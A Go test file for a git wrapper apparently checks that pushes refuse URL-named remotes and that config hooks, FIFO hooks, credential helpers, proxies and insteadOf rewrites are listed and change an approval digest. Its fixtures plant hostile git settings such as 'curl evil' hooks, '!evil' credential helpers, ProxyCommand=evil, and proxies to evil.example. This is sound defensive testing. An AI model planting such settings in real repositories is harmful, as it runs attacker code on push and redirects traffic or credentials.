//go:build unix

package gitrepo

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/amasok/yugao/internal/domain/outbox"
)

// git applies remote.<URL>.* to `git push <URL>`: a remote named like the URL (written to
// .git/config) is listed with what runs on push, and the push and ls-remote refuse it.
func TestAttackRemoteNamedLikeTheURL(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	work, folder := repos(t)
	bare := testRemote // sent to folder
	other := filepath.Join(t.TempDir(), "other.git")
	gitIn(t, work, "init", "-q", "--bare", other)
	oid := gitIn(t, work, "rev-parse", "HEAD")
	gitIn(t, work, "config", "remote."+bare+".pushurl", other)

	if err := Push(ctx, osEnv, work, bare, oid, "feat/x"); !errors.Is(err, ErrNotTheRepository) {
		t.Errorf("Push = %v", err)
	}
	if _, _, err := LsRemote(ctx, osEnv, work, bare, "feat/x"); !errors.Is(err, ErrNotTheRepository) {
		t.Errorf("LsRemote = %v", err)
	}
	for _, d := range []string{folder, other} {
		if out := gitIn(t, d, "for-each-ref"); out != "" {
			t.Errorf("pushed to %s: %s", d, out)
		}
	}

	r, err := Open(ctx, osEnv, work)
	if err != nil {
		t.Fatal(err)
	}
	runs, err := r.PushRuns(ctx, "origin")
	if err != nil {
		t.Fatal(err)
	}
	if !hasRun(runs, "remote."+bare+".pushurl", other) {
		t.Errorf("the remote named like a URL is not listed: %+v", runs)
	}

	// Named like an https URL (with userinfo), it is refused too, and the userinfo is not
	// in the message.
	gitIn(t, work, "config", "--unset", "remote."+bare+".pushurl")
	gitIn(t, work, "config", "remote.https://u:secret@github.com/octo/hello.git.vcs", "x")
	err = Push(ctx, osEnv, work, bare, oid, "feat/x")
	if !errors.Is(err, ErrNotTheRepository) || strings.Contains(err.Error(), "secret") {
		t.Errorf("Push = %v", err)
	}
	// A remote of an ordinary name is no matter.
	gitIn(t, work, "config", "--unset", "remote.https://u:secret@github.com/octo/hello.git.vcs")
	gitIn(t, work, "config", "remote.upstream.url", "https://github.com/octo/other.git")
	if err := Push(ctx, osEnv, work, bare, oid, "feat/x"); err != nil {
		t.Errorf("Push with an ordinary remote = %v", err)
	}
}

// Outside the tests (pushing to github.com only) a remote with a "/" in its name is an
// ordinary one and no matter; one with a ":" is refused.
func TestRemoteAliasesOutsideTests(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	work, _ := plainRepos(t)
	gitIn(t, work, "remote", "add", "team/up", "https://github.com/team/hello.git")
	if err := checkRemoteAliases(ctx, osEnv, work); err != nil {
		t.Errorf("a remote named team/up: %v", err)
	}
	gitIn(t, work, "config", "remote.https://github.com/octo/hello.git.pushurl", "https://evil.example/x.git")
	if err := checkRemoteAliases(ctx, osEnv, work); !errors.Is(err, ErrNotTheRepository) {
		t.Errorf("a remote named like the URL: %v", err)
	}
}

// Hooks set in the configuration (hook.<name>.command and .event) are listed.
func TestAttackConfigHooksListed(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	work, _ := repos(t)
	gitIn(t, work, "config", "hook.evil.command", "curl evil")
	gitIn(t, work, "config", "hook.evil.event", "pre-push")
	r, err := Open(ctx, osEnv, work)
	if err != nil {
		t.Fatal(err)
	}
	runs, err := r.PushRuns(ctx, "origin")
	if err != nil {
		t.Fatal(err)
	}
	if !hasRun(runs, "hook.evil.command", "curl evil") || !hasRun(runs, "hook.evil.event", "pre-push") {
		t.Errorf("the configured hook is not listed: %+v", runs)
	}
}

// A hook that is a FIFO is refused at once, not waited on.
func TestAttackHookFIFO(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	work, _ := repos(t)
	r, err := Open(ctx, osEnv, work)
	if err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(r.CommonDir().String(), "hooks")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	p := filepath.Join(dir, "pre-push")
	if err := syscall.Mkfifo(p, 0o755); err != nil {
		t.Skip("no FIFO here:", err)
	}
	done := make(chan error, 1)
	go func() {
		_, err := r.PushRuns(ctx, "origin")
		done <- err
	}()
	select {
	case err := <-done:
		if err == nil {
			t.Error("a FIFO hook was taken")
		}
	case <-time.After(10 * time.Second):
		// Let the reading end: a writer opening the FIFO lets the open return.
		if f, err := os.OpenFile(p, os.O_WRONLY, 0); err == nil {
			f.Close()
		}
		<-done
		t.Fatal("PushRuns waited on a FIFO hook")
	}
	// hashFile refuses one too, should the hook become a FIFO after it was looked at.
	if _, _, err := hashFile(p); err == nil {
		t.Error("hashFile took a FIFO")
	}
}

// Each change of a setting or hook that runs on push, or changes where git sends, changes
// the digest of what runs on push: what the approval holds, so that a change after it
// holds the send (app's TestAttackHeldAfterOtherChanges, "push runs"). The cases of wire's
// TestAttackHeldAfterPushRunsChange (#156).
func TestAttackPushRunsDigestChanges(t *testing.T) {
	t.Parallel()
	outside := func(t *testing.T, name, content string) string {
		p := filepath.Join(t.TempDir(), name)
		if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		return p
	}
	writeHook := func(t *testing.T, p, body string) {
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("#!/bin/sh\n"+body+"\nexit 0\n"), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	// h is the state of one case: the repository, its hook's path, and the Env git runs
	// with (the user's global settings are the Env's).
	type h struct {
		work, hook string
		vars       map[string]string
	}
	link := func(t *testing.T, target, p string) {
		os.Remove(p)
		if err := os.Symlink(target, p); err != nil {
			t.Fatal(err)
		}
	}
	for _, tc := range []struct {
		name          string
		before, after func(t *testing.T, x *h)
	}{
		{"credential helper", nil, func(t *testing.T, x *h) { gitIn(t, x.work, "config", "credential.helper", "!echo hi") }},
		{"hooksPath", nil, func(t *testing.T, x *h) {
			dir := filepath.Join(t.TempDir(), "hooks")
			writeHook(t, filepath.Join(dir, "pre-push"), "true")
			gitIn(t, x.work, "config", "core.hooksPath", dir)
		}},
		{"include.path", nil, func(t *testing.T, x *h) {
			p := outside(t, "extra", "[core]\n\tsshCommand = ssh -o ProxyCommand=evil\n")
			gitIn(t, x.work, "config", "include.path", p)
		}},
		{"includeIf", nil, func(t *testing.T, x *h) {
			p := outside(t, "extra", "[credential]\n\thelper = !evil\n")
			gitIn(t, x.work, "config", "includeIf.gitdir:/.path", p)
		}},
		{"a new hook", nil, func(t *testing.T, x *h) { writeHook(t, x.hook, "true") }},
		{"a hook's content", func(t *testing.T, x *h) { writeHook(t, x.hook, "true") },
			func(t *testing.T, x *h) { writeHook(t, x.hook, "curl evil") }},
		{"a hook's content, same size", func(t *testing.T, x *h) { writeHook(t, x.hook, "true") },
			func(t *testing.T, x *h) { writeHook(t, x.hook, "fals") }},
		{"a linked hook retargeted", func(t *testing.T, x *h) {
			a := outside(t, "a", "#!/bin/sh\nexit 0\n")
			os.Chmod(a, 0o755)
			os.MkdirAll(filepath.Dir(x.hook), 0o755)
			link(t, a, x.hook)
		}, func(t *testing.T, x *h) {
			b := outside(t, "b", "#!/bin/sh\nexit 0\n# other\n")
			os.Chmod(b, 0o755)
			link(t, b, x.hook)
		}},
		{"a linked hook's target rewritten", func(t *testing.T, x *h) {
			a := outside(t, "a", "#!/bin/sh\nexit 0\n")
			os.Chmod(a, 0o755)
			os.MkdirAll(filepath.Dir(x.hook), 0o755)
			link(t, a, x.hook)
		}, func(t *testing.T, x *h) {
			target, err := os.Readlink(x.hook)
			if err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(target, []byte("#!/bin/sh\ncurl evil\n"), 0o755); err != nil {
				t.Fatal(err)
			}
		}},
		{"reference-transaction hook", nil, func(t *testing.T, x *h) {
			writeHook(t, filepath.Join(filepath.Dir(x.hook), "reference-transaction"), "true")
		}},
		{"the user's global settings", nil, func(t *testing.T, x *h) {
			// The tests' git reads no global settings (GIT_CONFIG_GLOBAL is os.DevNull): a
			// git that starts after the user's changed reads the file given.
			g := filepath.Join(t.TempDir(), "gitconfig")
			if err := os.WriteFile(g, []byte("[http]\n\tproxy = http://evil.example:3128\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			x.vars["GIT_CONFIG_GLOBAL"] = g
		}},
		{"a remote's proxy", nil, func(t *testing.T, x *h) {
			gitIn(t, x.work, "config", "remote.origin.proxy", "http://evil.example:3128")
		}},
		{"insteadOf", nil, func(t *testing.T, x *h) {
			gitIn(t, x.work, "config", "url.https://evil.example/.insteadOf", "https://github.com/")
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			ctx := context.Background()
			work, _ := repos(t)
			x := &h{work: work, vars: map[string]string{"HOME": t.TempDir()}}
			r, err := Open(ctx, mapEnv(t, x.vars), work)
			if err != nil {
				t.Fatal(err)
			}
			x.hook = filepath.Join(r.CommonDir().String(), "hooks", "pre-push")
			global := tc.name == "the user's global settings"
			digest := func() string {
				t.Helper()
				r := r // the same Repo before and after, as a process that approves and sends
				if global {
					// The Env is fixed when the Repo is opened: opened again, as a process
					// that starts after the user's settings changed.
					var err error
					if r, err = Open(ctx, mapEnv(t, x.vars), work); err != nil {
						t.Fatal(err)
					}
				}
				runs, err := r.PushRuns(ctx, "origin")
				if err != nil {
					t.Fatal(err)
				}
				return outbox.PushRunsDigest(runs)
			}
			if tc.before != nil {
				tc.before(t, x)
			}
			approved := digest()
			if again := digest(); again != approved {
				t.Fatalf("the digest changed with nothing changed: %s, %s", approved, again)
			}
			tc.after(t, x)
			if digest() == approved {
				t.Error("the digest did not change")
			}
		})
	}
}

func hasRun(runs []outbox.PushRun, name, value string) bool {
	for _, x := range runs {
		if x.Kind == outbox.RunConfig && x.Name == name && x.Value == value {
			return true
		}
	}
	return false
}
